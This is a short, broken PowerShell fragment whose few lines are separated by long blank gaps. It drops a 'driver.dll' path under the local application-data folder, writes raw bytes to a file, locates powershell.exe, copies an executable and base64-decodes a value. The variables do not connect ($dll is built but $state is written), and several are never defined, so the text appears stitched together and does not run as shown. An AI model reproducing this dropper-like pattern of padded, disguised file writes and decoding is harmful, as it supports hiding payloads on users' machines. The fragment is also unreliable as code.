$data = [Environment]::GetFolderPath('LocalApplicationData')
$dll = Join-Path $data 'driver.dll'
[IO.File]::WriteAllBytes($state, $bytes)






























$shell = Join-Path ([Environment]::GetFolderPath('System')) 'WindowsPowerShell\v1.0\powershell.exe'






























Copy-Item $verifiedExe $destination
$decoded = [Convert]::FromBase64String($signature)
